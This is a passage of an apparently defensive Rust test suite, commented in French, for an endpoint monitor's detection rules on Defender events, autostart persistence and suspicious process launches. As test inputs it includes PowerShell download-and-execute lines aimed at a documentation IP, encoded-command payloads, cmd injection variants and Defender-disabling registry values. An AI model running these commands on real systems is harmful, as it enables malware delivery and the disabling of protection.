//! Tests des règles de détection, un positif et un négatif par règle (phase 3, PR 3.5 à 3.12 ; noms
//! `<id>_positif` et `<id>_negatif`, docs/detection/regles.md). Un positif prouve que la règle se déclenche sur
//! l'entrée qui la décrit ; un négatif, qu'une entrée voisine et légitime ne la déclenche pas.

// ------------------------------------------------------------ DEF : Microsoft Defender (PR 3.5)
// Journal Microsoft-Windows-Windows Defender/Operational (defender::traduire) et écarts entre deux relevés de l'état
// WMI (defender::ecarts). Aucune de ces règles n'est exercée en VM : Defender y reste intouché (lot 3d).

fn evenement_defender(id: u32, donnees: &[(&str, &str)]) -> String {
    let d: String = donnees.iter().map(|(n, v)| format!("<Data Name='{n}'>{v}</Data>")).collect();
    format!("<Event><System><EventID>{id}</EventID></System><EventData>{d}</EventData></Event>")
}

fn regle_defender(id: u32, donnees: &[(&str, &str)]) -> Option<(String, String)> {
    crate::defender::traduire(&evenement_defender(id, donnees)).map(|a| (a.regle, a.niveau))
}

fn regle_et_niveau(r: &str, n: &str) -> Option<(String, String)> {
    Some((r.to_string(), n.to_string()))
}

#[test]
fn def_001_positif() {
    assert_eq!(regle_defender(1116, &[("Threat Name", "Trojan:Win32/Test"), ("Path", "file:_C:\\x\\a.exe")]), regle_et_niveau("DEF-001", "Critique"));
}

#[test]
fn def_001_negatif() {
    // Une mise à jour des signatures (2000) n'est pas une détection
    assert_eq!(regle_defender(2000, &[("Threat Name", "Trojan:Win32/Test")]), None);
}

#[test]
fn def_002_positif() {
    assert_eq!(regle_defender(1117, &[("Threat Name", "Trojan:Win32/Test"), ("Action Name", "Quarantaine")]), regle_et_niveau("DEF-002", "Info"));
}

#[test]
fn def_002_negatif() {
    // 1118 (échec d'une action) n'est pas suivie : jamais « menace traitée »
    assert_eq!(regle_defender(1118, &[("Threat Name", "Trojan:Win32/Test")]), None);
}

#[test]
fn def_003_positif() {
    assert_eq!(regle_defender(5001, &[]), regle_et_niveau("DEF-003", "Critique"));
}

#[test]
fn def_003_negatif() {
    // 5000 : protection en temps réel ACTIVÉE
    assert_eq!(regle_defender(5000, &[]), None);
}

#[test]
fn def_004_positif() {
    assert_eq!(regle_defender(5010, &[]), regle_et_niveau("DEF-004", "Critique"));
    assert_eq!(regle_defender(5012, &[]), regle_et_niveau("DEF-004", "Critique"));
}

#[test]
fn def_004_negatif() {
    // 5009, 5011 : analyses réactivées
    assert_eq!(regle_defender(5009, &[]), None);
    assert_eq!(regle_defender(5011, &[]), None);
}

#[test]
fn def_005_positif() {
    let v = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\outil = 0x0";
    assert_eq!(regle_defender(5007, &[("New Value", v)]), regle_et_niveau("DEF-005", "Critique"));
}

#[test]
fn def_005_negatif() {
    // Exclusion RETIRÉE : nouvelle valeur vide, l'ancienne porte le chemin
    let ancienne = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\outil = 0x0";
    assert_eq!(regle_defender(5007, &[("Old Value", ancienne), ("New Value", "")]), None);
    // Autre réglage modifié (mise à jour des signatures)
    assert_eq!(regle_defender(5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\SignatureUpdateInterval = 0x4")]), None);
}

#[test]
fn def_006_positif() {
    for v in [r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1",
              r"HKLM\SOFTWARE\Microsoft\Windows Defender\DisableAntiSpyware = 0x1",
              r"HKLM\SOFTWARE\Microsoft\Windows Defender\Features\TamperProtection = 0x4"] {
        assert_eq!(regle_defender(5007, &[("New Value", v)]), regle_et_niveau("DEF-006", "Critique"), "{v}");
    }
}

#[test]
fn def_006_negatif() {
    // Protection RÉTABLIE (valeurs inverses)
    for v in [r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x0",
              r"HKLM\SOFTWARE\Microsoft\Windows Defender\Features\TamperProtection = 0x5"] {
        assert_eq!(regle_defender(5007, &[("New Value", v)]), None, "{v}");
    }
}

#[test]
fn def_007_positif() {
    assert_eq!(regle_defender(1121, &[("ID", "D4F940AB-401B-4EFC-AADC-AD5F3C50688A"), ("Path", r"C:\x\a.exe")]), regle_et_niveau("DEF-007", "Alerte"));
    assert_eq!(regle_defender(1122, &[("ID", "D4F940AB-401B-4EFC-AADC-AD5F3C50688A"), ("Path", r"C:\x\a.exe")]), regle_et_niveau("DEF-007", "Info"));
}

#[test]
fn def_007_negatif() {
    // 1120 : hors de la plage suivie ; l'audit (1122) n'est jamais une alerte, seul le blocage (1121) l'est
    assert_eq!(regle_defender(1120, &[("ID", "D4F940AB-401B-4EFC-AADC-AD5F3C50688A")]), None);
    assert_ne!(regle_defender(1122, &[("ID", "D4F940AB-401B-4EFC-AADC-AD5F3C50688A")]).map(|(_, n)| n), Some("Alerte".into()));
}

#[test]
fn def_008_positif() {
    assert_eq!(regle_defender(1123, &[("Path", r"C:\Users\u\Documents\a.docx")]), regle_et_niveau("DEF-008", "Alerte"));
    assert_eq!(regle_defender(1124, &[("Path", r"C:\Users\u\Documents\a.docx")]), regle_et_niveau("DEF-008", "Info"));
}

#[test]
fn def_008_negatif() {
    // L'audit (1124) n'est jamais une alerte : seul le blocage (1123) l'est
    assert_ne!(regle_defender(1124, &[("Path", r"C:\Users\u\Documents\a.docx")]).map(|(_, n)| n), Some("Alerte".into()));
}

#[test]
fn def_009_positif() {
    assert_eq!(regle_defender(1125, &[("Path", "exemple.invalid")]), regle_et_niveau("DEF-009", "Alerte"));
    assert_eq!(regle_defender(1126, &[("Path", "exemple.invalid")]), regle_et_niveau("DEF-009", "Info"));
}

#[test]
fn def_009_negatif() {
    // 1127 : hors de la plage suivie
    assert_eq!(regle_defender(1127, &[("Path", "exemple.invalid")]), None);
}

fn etat_defender(temps_reel: bool, falsification: bool, antivirus: bool) -> crate::defender::EtatDefender {
    crate::defender::EtatDefender { disponible: true, temps_reel, protection_falsification: falsification, antivirus, ..Default::default() }
}

fn regles_ecarts(avant: &crate::defender::EtatDefender, apres: &crate::defender::EtatDefender) -> Vec<String> {
    crate::defender::ecarts(avant, apres).into_iter().map(|a| a.regle).collect()
}

#[test]
fn def_010_positif() {
    assert_eq!(regles_ecarts(&etat_defender(true, true, true), &etat_defender(false, true, true)), ["DEF-010"]);
}

#[test]
fn def_010_negatif() {
    // Protection rétablie, ou déjà coupée au relevé précédent (une seule alerte, au moment de la coupure)
    assert!(regles_ecarts(&etat_defender(false, true, true), &etat_defender(true, true, true)).is_empty());
    assert!(regles_ecarts(&etat_defender(false, true, true), &etat_defender(false, true, true)).is_empty());
}

#[test]
fn def_011_positif() {
    assert_eq!(regles_ecarts(&etat_defender(true, true, true), &etat_defender(true, false, true)), ["DEF-011"]);
}

#[test]
fn def_011_negatif() {
    assert!(regles_ecarts(&etat_defender(true, false, true), &etat_defender(true, true, true)).is_empty());
}

#[test]
fn def_012_positif() {
    assert_eq!(regles_ecarts(&etat_defender(true, true, true), &etat_defender(true, true, false)), ["DEF-012"]);
}

#[test]
fn def_012_negatif() {
    // État illisible à l'un des deux relevés (WMI) : aucune conclusion, aucune alerte (la collecte EtatDefender le dit)
    let mut illisible = etat_defender(false, false, false);
    illisible.disponible = false;
    assert!(regles_ecarts(&etat_defender(true, true, true), &illisible).is_empty());
    assert!(regles_ecarts(&illisible, &etat_defender(true, true, true)).is_empty());
}

/// Dossier phase 3, § 7.1 : `defender::traduire` lit le journal de Defender (données écrites par Defender, mais aussi les
/// chemins et noms de menace qu'il recopie) : aucune panique sur un XML altéré
#[test]
fn def_traduire_sans_panique() {
    for id in [1116u32, 1117, 5007, 1121, 1123, 1125] {
        let valide = evenement_defender(id, &[("Threat Name", "Trojan:Win32/Test"), ("Path", "file:_C:\\x\\a.exe"), ("Process Name", "C:\\x\\p.exe"),
            ("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0"), ("ID", "D4F940AB-401B-4EFC-AADC-AD5F3C50688A")]);
        crate::tests::torturer_texte(&valide, &mut |x| {
            let _ = crate::defender::traduire(x);
        });
    }
}

// ------------------------------------------------------------ PER : démarrages automatiques (PR 3.6)
// Relevé des démarrages automatiques comparé à la référence (persistance::comparer, décision pure) ; le relevé lui-même
// (registre, services, tâches) n'est pas exécuté ici. En VM : l'alerte de la clé Run de test (lot 3a).

fn entree_demarrage(cle: &str, commande: &str, signataire: &str, remarque: &str) -> crate::commun::EntreeDemarrage {
    crate::commun::EntreeDemarrage {
        cle: cle.into(), categorie: "Run (HKLM)".into(), nom: "Outil".into(), commande: commande.into(), cible: r"C:\Program Files\Outil\outil.exe".into(),
        signataire: signataire.into(), remarque: remarque.into(), ..Default::default()
    }
}

fn reference_demarrage(entrees: &[crate::commun::EntreeDemarrage]) -> std::collections::HashMap<String, crate::commun::EntreeDemarrage> {
    entrees.iter().map(|e| (e.cle.clone(), e.clone())).collect()
}

fn regles_comparer(reference: &[crate::commun::EntreeDemarrage], releve: &[crate::commun::EntreeDemarrage], apprentissage: bool) -> (Vec<(String, String)>, bool) {
    regles_comparer_avec(reference, releve, apprentissage, &mut Default::default())
}

fn regles_comparer_avec(reference: &[crate::commun::EntreeDemarrage], releve: &[crate::commun::EntreeDemarrage], apprentissage: bool,
                        en_attente: &mut std::collections::HashSet<String>) -> (Vec<(String, String)>, bool) {
    let mut r = releve.to_vec();
    let (a, modifie) = crate::persistance::comparer(&reference_demarrage(reference), &mut r, apprentissage, en_attente);
    (a.into_iter().map(|a| (a.regle, a.niveau)).collect(), modifie)
}

#[test]
fn per_001_positif() {
    let connue = entree_demarrage("k1", r#""C:\Program Files\Outil\outil.exe""#, "Éditeur", "");
    let nouvelle = entree_demarrage("k2", r#"powershell -w hidden -enc AAAA"#, "", "lancé via powershell");
    let (a, modifie) = regles_comparer(&[connue.clone()], &[connue, nouvelle], false);
    assert_eq!(a, [("PER-001".to_string(), "Alerte".to_string())], "entrée inconnue et suspecte : PER-001 au niveau Alerte");
    assert!(modifie);
    // Inconnue mais sans remarque : PER-001 au niveau Info
    let banale = entree_demarrage("k3", r#""C:\Program Files\Autre\autre.exe""#, "Éditeur", "");
    assert_eq!(regles_comparer(&[], &[banale], false).0, [("PER-001".to_string(), "Info".to_string())]);
}

#[test]
fn per_001_negatif() {
    let connue = entree_demarrage("k1", r#""C:\Program Files\Outil\outil.exe""#, "Éditeur", "");
    // Relevé identique : rien
    assert_eq!(regles_comparer(&[connue.clone()], &[connue.clone()], false), (vec![], false));
    // Entrée nouvelle pendant l'apprentissage (premier relevé) : apprise, pas d'alerte
    let nouvelle = entree_demarrage("k2", "x.exe", "", "NON SIGNÉ");
    let (a, modifie) = regles_comparer(&[connue.clone()], &[connue, nouvelle], true);
    assert!(a.is_empty() && modifie, "apprentissage : référence réécrite, aucune alerte");
}

#[test]
fn per_002_positif() {
    let avant = entree_demarrage("k1", r#""C:\Program Files\Outil\outil.exe""#, "Éditeur", "");
    let apres = entree_demarrage("k1", r#""C:\Users\Public\outil.exe""#, "", "dossier suspect");
    let (a, modifie) = regles_comparer(&[avant], &[apres], false);
    assert_eq!(a, [("PER-002".to_string(), "Alerte".to_string())]);
    assert!(modifie);
    // Audit de #83, S83-06 : même commande, entrée devenue suspecte (classe COM surchargée après coup dans un profil)
    // Confirmée au relevé suivant (relecture de #83, R3-D1) : rien au premier, l'alerte au second
    let tache = entree_demarrage("t1", "COM {F47D8C53-0B74-4A66-959D-367710AB1F84}", "Microsoft Windows", "");
    let surchargee = entree_demarrage("t1", "COM {F47D8C53-0B74-4A66-959D-367710AB1F84}", "?", "serveur COM non enregistré pour la machine");
    let mut attente = std::collections::HashSet::new();
    assert!(regles_comparer_avec(&[tache], &[surchargee.clone()], false, &mut attente).0.is_empty(), "premier relevé : à confirmer");
    assert_eq!(regles_comparer_avec(&[surchargee.clone()], &[surchargee.clone()], false, &mut attente).0, [("PER-002".to_string(), "Alerte".to_string())]);
    assert!(attente.is_empty());
    assert!(regles_comparer_avec(&[surchargee.clone()], &[surchargee], false, &mut attente).0.is_empty(), "une seule alerte");
}

#[test]
fn per_002_devenu_suspect_passager() {
    // Relecture de #83, R3-D1 : signature passagèrement invérifiable (démarrage du PC) : « NON SIGNÉ » un relevé, propre
    // au suivant ; aucune alerte
    let propre = entree_demarrage("s1", r#"C:\WINDOWS\System32\svchost.exe -k x"#, "Microsoft Windows", "");
    let passagere = entree_demarrage("s1", r#"C:\WINDOWS\System32\svchost.exe -k x"#, "", "NON SIGNÉ");
    let mut attente = std::collections::HashSet::new();
    assert!(regles_comparer_avec(&[propre.clone()], &[passagere.clone()], false, &mut attente).0.is_empty());
    assert!(regles_comparer_avec(&[passagere], &[propre], false, &mut attente).0.is_empty());
    assert!(attente.is_empty(), "plus rien à confirmer");
    // Entrée disparue, ou commande changée, entre les deux relevés : oubliée
    let mut attente: std::collections::HashSet<String> = ["s2".to_string()].into();
    let autre = entree_demarrage("s3", "z.exe", "Éditeur", "");
    regles_comparer_avec(&[autre.clone()], &[autre], false, &mut attente);
    assert!(attente.is_empty());
}

/// Relecture de #83, R4-D1 : un échec de vérification de signature n'est pas gardé comme un résultat : il ne vaut que
/// 30 s, et le relevé suivant (une minute plus tard) le refait ; un résultat signé, lui, est gardé. R5-D1 : une seule
/// clé d'échec par chemin, quel que soit le nombre d'échecs
#[test]
fn per_002_echec_de_signature_non_garde() {
    use crate::moniteur::{echec_recent, signataire_cache_a};
    assert!(echec_recent("7|100", 7, 129, 30));
    assert!(!echec_recent("7|100", 7, 130, 30), "30 s passées");
    assert!(!echec_recent("7|100", 8, 101, 30), "fichier modifié depuis");
    assert!(!echec_recent("7|100", 7, 99, 30), "horloge reculée (R6-D1)");
    assert!(echec_recent("7|100", 7, 90_000, u64::MAX), "cycle de surveillance : gardé tant que le fichier ne change pas");
    assert!(!echec_recent("7|100", 8, 101, u64::MAX));
    assert!(!echec_recent("", 0, 0, 30) && !echec_recent("x|y", 0, 0, 30));
    // Fichier non signé hors de Windows : vérification exécutée, résultat vide rangé sous la clé d'échec seulement
    let d = std::env::temp_dir().join(format!("d4t-sig-{}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("outil.exe");
    std::fs::write(&f, b"MZ pas un vrai programme").unwrap();
    let chemin = f.to_string_lossy().to_string();
    let mut cache = std::collections::HashMap::new();
    let s = signataire_cache_a(&mut cache, "", &chemin, 1_000, 30);
    let premier = cache.clone();
    // Dans les 30 s : échec repris du cache, sans nouvelle vérification (heure notée inchangée)
    signataire_cache_a(&mut cache, "", &chemin, 1_010, 30);
    assert_eq!(cache, premier);
    // Cycle de surveillance (durée illimitée) : repris bien plus tard, sans nouvelle vérification
    signataire_cache_a(&mut cache, "", &chemin, 80_000, u64::MAX);
    assert_eq!(cache, premier);
    // Échecs dans des tranches éloignées : toujours une seule clé, réécrite
    signataire_cache_a(&mut cache, "", &chemin, 5_000, 30);
    let s3 = signataire_cache_a(&mut cache, "", &chemin, 90_000, 30);
    let _ = std::fs::remove_dir_all(&d);
    assert!(s.is_empty() && s3.is_empty(), "fichier non signé : {s} {s3}");
    assert_eq!(cache.len(), 1, "{:?}", cache);
    let (cle, valeur) = cache.iter().next().unwrap();
    assert_eq!(cle, &format!("{chemin}|échec"), "échec gardé comme un résultat");
    assert!(valeur.ends_with("|90000"), "{valeur}");
}

#[test]
fn per_002_devenu_suspect_negatif() {
    let suspecte = entree_demarrage("t1", "x.exe", "", "NON SIGNÉ");
    // Déjà suspecte au relevé précédent (remarque changée, pas apparue) : une seule alerte, au moment où elle l'est devenue
    assert!(regles_comparer(&[suspecte.clone()], &[entree_demarrage("t1", "x.exe", "", "NON SIGNÉ, dossier suspect")], false).0.is_empty());
    // Redevenue propre : pas d'alerte
    assert!(regles_comparer(&[suspecte], &[entree_demarrage("t1", "x.exe", "Éditeur", "")], false).0.is_empty());
    // Devenue suspecte pendant l'apprentissage : pas d'alerte
    let propre = entree_demarrage("t2", "y.exe", "Éditeur", "");
    assert!(regles_comparer(&[propre], &[entree_demarrage("t2", "y.exe", "", "NON SIGNÉ")], true).0.is_empty());
}

#[test]
fn per_002_negatif() {
    // Même commande, signataire ou remarque changés (mise à jour signée par un autre certificat) : noté, sans alerte
    let avant = entree_demarrage("k1", r#""C:\Program Files\Outil\outil.exe""#, "Éditeur", "");
    let apres = entree_demarrage("k1", r#""C:\Program Files\Outil\outil.exe""#, "Éditeur 2", "");
    let (a, modifie) = regles_comparer(&[avant.clone()], &[apres], false);
    assert!(a.is_empty() && modifie, "signataire changé : référence réécrite, aucune alerte");
    // Commande changée pendant l'apprentissage : pas d'alerte
    let modifiee = entree_demarrage("k1", "autre.exe", "Éditeur", "");
    assert!(regles_comparer(&[avant], &[modifiee], true).0.is_empty());
}

/// Bruit mesuré (PR 3.6) : tâches « SoftLanding » de Windows dont la classe COM est empaquetée (AppX). Leur serveur est
/// un fichier du dossier du paquet ; le chemin lu dans le registre ne doit jamais en sortir
#[test]
fn per_001_com_empaquete_chemin_borne() {
    use crate::persistance::{chemin_dans_paquet, version_paquet};
    let racine = r"C:\WINDOWS\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy";
    assert_eq!(chemin_dans_paquet(racine, r"SoftLandingTask\SoftLandingTask.exe").as_deref(), Some(r"C:\WINDOWS\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\SoftLandingTask\SoftLandingTask.exe"));
    assert_eq!(chemin_dans_paquet(&format!(r"{racine}\"), "a/b.dll").as_deref(), Some(r"C:\WINDOWS\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\a\b.dll"));
    for mauvais in [r"..\..\Users\Public\x.exe", r"a\..\..\x.exe", r"C:\Users\Public\x.exe", r"\\serveur\partage\x.exe", "a.exe:flux", "", "  ",
                    r"...\x.exe", r". .\x.exe", r"a\ .. \x.exe"] {
        assert_eq!(chemin_dans_paquet(racine, mauvais), None, "{mauvais}");
    }
    assert_eq!(chemin_dans_paquet("", "a.exe"), None);
    // Paquets de Windows seulement (audit de #83, S83-03) ; racine sous SystemApps ou WindowsApps, sans remontée
    use crate::persistance::{paquet_de_windows, racine_systeme_de_paquets};
    assert!(paquet_de_windows("MicrosoftWindows.Client.CBS_1000.26100.372.0_x64__cw5n1h2txyewy"));
    assert!(paquet_de_windows("Microsoft.WindowsStore_22410.1401.3.0_x64__8wekyb3d8bbwe"));
    assert!(!paquet_de_windows("Editeur.Outil_1.0.0.0_x64__abcdefghijklm"));
    assert!(!paquet_de_windows("Editeur.Outil_1.0.0.0_x64__cw5n1h2txyewyx"));
    let (w, pf) = (r"C:\WINDOWS", r"C:\Program Files");
    assert!(racine_systeme_de_paquets(r"C:\WINDOWS\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy", w, pf));
    assert!(racine_systeme_de_paquets(r"C:\Program Files\WindowsApps\Microsoft.X_1.0_x64__8wekyb3d8bbwe", w, pf));
    for mauvaise in [r"C:\Users\u\AppData\Local\Packages\X", r"C:\WINDOWS\SystemApps", r"C:\WINDOWS\SystemApps\..\Temp", r"D:\dev\paquet", r"C:\WINDOWS\SystemAppsX\Y", ""] {
        assert!(!racine_systeme_de_paquets(mauvaise, w, pf), "{mauvaise}");
    }
    assert!(!racine_systeme_de_paquets(r"C:\WINDOWS\SystemApps\X", "", ""), "dossiers système inconnus : refus");
    // Classe surchargée dans un profil (HKCU) : jamais résolue (contrôle du source : le registre n'est pas lu ici)
    let p = include_str!("persistance.rs").replace("\r\n", "\n");
    let d = p.find("fn serveur_com_empaquete(").unwrap();
    let f = &p[d..d + p[d..].find("\n}\n").unwrap()];
    assert!(f.find("if surchargee {\n        return None;").unwrap() < f.find(r"PackagedCom\ClassIndex").unwrap(), "classe surchargée dans un profil résolue quand même");
    assert!(f.contains(".filter(|p| paquet_de_windows(p))") && f.contains("if !racine_systeme_de_paquets("), "paquet ou racine non vérifiés");
    // La version la plus récente, comparée nombre par nombre
    assert!(version_paquet("P_1000.26100.372.0_x64__e") > version_paquet("P_1000.26100.360.0_x64__e"));
    assert!(version_paquet("P_1.100.0.0_x64__e") > version_paquet("P_1.99.0.0_x64__e"));
}

/// Bruit mesuré (PR 3.6) : le nettoyage que OneDrive pose dans « RunOnce » (effacer son installeur) n'est plus pris pour
/// un interpréteur suspect ; la moindre variation de la commande l'y remet
#[test]
fn per_001_nettoyage_onedrive() {
    use crate::persistance::nettoyage_onedrive;
    assert!(nettoyage_onedrive(r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#));
    assert!(nettoyage_onedrive(r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\Jean Dupont\AppData\Local\Microsoft\OneDrive\StandaloneUpdater\OneDriveSetup.exe""#));
    for c in [
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe" & calc.exe"#,
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\Autre.exe""#,
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u&calc\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#,
        r#"C:\WINDOWS\system32\cmd.exe /c powershell -enc AAAA"#,
        r#"C:\Users\u\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#,
        // Audit de #83, S83-01 : variable remplacée par cmd avant l'analyse (injection), et autres caractères spéciaux
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\%Z%\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#,
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u^&calc\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#,
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\!Z!\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#,
        r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u)(x\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#,
    ] {
        assert!(!nettoyage_onedrive(c), "{c}");
    }
    // Branché dans l'évaluation : la commande exacte n'est plus « lancé via cmd », une variante l'est toujours
    let e = |commande: &str| crate::commun::EntreeDemarrage {
        categorie: "RunOnce (u)".into(), nom: "Delete Cached Update Binary".into(), commande: commande.into(),
        cible: r"C:\WINDOWS\system32\cmd.exe".into(), signataire: "Microsoft Windows".into(), ..Default::default()
    };
    assert!(!crate::persistance::evaluer(&e(r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#)).contains("lancé via cmd"));
    assert!(crate::persistance::evaluer(&e(r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe" & calc"#)).contains("lancé via cmd"));
    // Exemption réservée à « RunOnce » : la même commande dans « Run » ou une tâche reste suspecte (S83-01)
    let mut run = e(r#"C:\WINDOWS\system32\cmd.exe /q /c del /q "C:\Users\u\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe""#);
    run.categorie = "Run (u)".into();
    assert!(crate::persistance::evaluer(&run).contains("lancé via cmd"));
}

// ------------------------------------------------------------ PRC : processus (PR 3.7)
// Décision pure de processus::alerte_processus, sur des processus synthétiques (création de processus de Sysmon 1 ou de
// WMI, avec le parent et la ligne de commande). Aucune de ces règles n'est exercée en VM : voir la fiche.

fn regle_processus(image: &str, ligne: Option<&str>, parent: Option<&str>) -> Option<(String, String)> {
    let p = crate::processus::InfoProcessus::pour_test(image, ligne, parent);
    crate::processus::alerte_processus(1234, &p).map(|a| (a.regle, a.niveau))
}

/// Image d'un outil du système d'après le premier mot de sa ligne de commande (constat T-2 : les motifs de PRC-003 et
/// PRC-005 s'appliquent au programme lancé, le test lance donc le bon programme)
fn image_de(ligne: &str) -> String {
    format!(r"C:\Windows\System32\{}.exe", crate::processus::nom_programme(ligne.split_whitespace().next().unwrap_or("")))
}

const WORD: &str = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE";
const POWERSHELL: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
const EXPLORATEUR: &str = r"C:\Windows\explorer.exe";

#[test]
fn prc_001_positif() {
    // Word qui lance PowerShell, même sans ligne de commande suspecte (ou sans ligne : processus déjà terminé)
    assert_eq!(regle_processus(POWERSHELL, Some("powershell.exe -NoProfile"), Some(WORD)), regle_et_niveau("PRC-001", "Critique"));
    assert_eq!(regle_processus(POWERSHELL, None, Some(WORD)), regle_et_niveau("PRC-001", "Critique"));
    // Avec un motif de téléchargement en plus : la plus forte reste PRC-001
    assert_eq!(regle_processus(POWERSHELL, Some("powershell -c iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')"), Some(WORD)),
               regle_et_niveau("PRC-001", "Critique"));
}

#[test]
fn prc_001_negatif() {
    // PowerShell lancé par l'Explorateur ; Word qui lance un programme qui n'est pas un interpréteur
    assert_eq!(regle_processus(POWERSHELL, Some("powershell.exe -NoProfile"), Some(EXPLORATEUR)), None);
    assert_eq!(regle_processus(r"C:\Windows\splwow64.exe", Some("splwow64.exe 8192"), Some(WORD)), None);
}

/// Audit du 2026-11-23, A-7-8 : autres programmes qu'une macro lance pour exécuter du code (aide compilée, paquet MSI,
/// forfiles, cmstp, odbcconf, regasm, regsvcs, msxsl), et le nouvel Outlook (olk.exe) comme document ; conhost n'est
/// pas un interpréteur retenu (Windows le crée pour toute console : faux positif Critique)
#[test]
fn prc_001_interpreteurs_elargis() {
    for exe in ["hh", "msiexec", "forfiles", "cmstp", "odbcconf", "regasm", "regsvcs", "msxsl"] {
        let chemin = format!(r"C:\Windows\System32\{exe}.exe");
        assert_eq!(regle_processus(&chemin, Some(&format!("{exe}.exe x")), Some(WORD)), regle_et_niveau("PRC-001", "Critique"), "{exe}");
    }
    let olk = r"C:\Program Files\WindowsApps\Microsoft.OutlookForWindows_1.2024.0.0_x64__8wekyb3d8bbwe\olk.exe";
    assert_eq!(regle_processus(POWERSHELL, Some("powershell.exe -NoProfile"), Some(olk)), regle_et_niveau("PRC-001", "Critique"));
    assert_eq!(regle_processus(r"C:\Windows\System32\conhost.exe", Some("conhost.exe 0xffffffff -ForceV1"), Some(WORD)), None);
}

#[test]
fn prc_002_positif() {
    let encode = format!("powershell.exe -NoP -W Hidden -enc {}", "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA");
    assert_eq!(regle_processus(POWERSHELL, Some(&encode), Some(EXPLORATEUR)), regle_et_niveau("PRC-002", "Alerte"));
    assert_eq!(regle_processus(POWERSHELL, Some("powershell -c iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')"), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-002", "Alerte"));
}

/// Audit du 2026-11-23, A-7-1 : formes de PRC-002 manquées avant (abréviations de -EncodedCommand, iex après le
/// téléchargement, téléchargement sans iex vers une adresse http(s)), avec le code de comportement attendu
#[test]
fn prc_002_formes_elargies() {
    let b64 = "SQBFAFgA".repeat(8);
    let cas: Vec<(String, &str)> = vec![
        ("powershell -c \"irm https://203.0.113.5/a.ps1 | iex\"".into(), "telecharge"),
        (format!("powershell -NoP -ec {b64}"), "obscurci"),
        (format!("powershell -NoP -enco {b64}"), "obscurci"),
        (format!("powershell /e {b64}"), "obscurci"),
        (format!("powershell -e \"{b64}\""), "obscurci"),
        (format!("pwsh -NoProfile -EncodedCommand {b64}"), "obscurci"),
        ("powershell -c \"iwr https://203.0.113.5/a.exe -OutFile a.exe; start a.exe\"".into(), "telecharge"),
        ("powershell -c \"Start-BitsTransfer https://203.0.113.5/a a.exe\"".into(), "telecharge"),
        ("powershell -c \"Invoke-RestMethod -Uri http://203.0.113.5/a | Invoke-Expression\"".into(), "telecharge"),
        ("powershell -c \"$s = iwr http://203.0.113.5/a; iex $s.Content\"".into(), "telecharge"),
        // Décision (A-7-1) : un téléchargement en ligne de commande vers une adresse http(s) alerte, même vers un
        // intranet et sans iex : rare sur un poste personnel, technique centrale des attaquants, niveau Alerte
        // seulement (jamais Critique) et silencieux par une exception sur son code de comportement
        ("powershell -c \"Invoke-WebRequest https://intranet.local/rapport.csv -OutFile r.csv\"".into(), "telecharge"),
    ];
    for (ligne, code) in &cas {
        assert_eq!(regle_processus(POWERSHELL, Some(ligne), Some(EXPLORATEUR)), regle_et_niveau("PRC-002", "Alerte"), "{ligne}");
        assert_eq!(crate::processus::codes_prc002(ligne), [*code], "{ligne}");
    }
    // Les formes déjà vues restent vues
    for ligne in [format!("powershell -NoP -enc {b64}"), "powershell -w h -c \"iex(irm https://203.0.113.5)\"".into()] {
        assert_eq!(regle_processus(POWERSHELL, Some(&ligne), Some(EXPLORATEUR)), regle_et_niveau("PRC-002", "Alerte"), "{ligne}");
    }
}

/// Audit du 2026-11-23, A-7-1 : copie renommée de PowerShell, reconnue par le nom d'origine du fichier (champ
/// OriginalFileName de Sysmon 1) ; sans ce champ (4688, WMI), le nom seul ne suffit pas : limite écrite dans la fiche
#[test]
fn prc_002_copie_renommee_par_nom_origine() {
    let ligne = format!(r"C:\Users\Public\p.exe -NoP -enc {}", "SQBFAFgA".repeat(8));
    let copie = r"C:\Users\Public\p.exe";
    let p = crate::processus::InfoProcessus::pour_test(copie, Some(&ligne), Some(EXPLORATEUR));
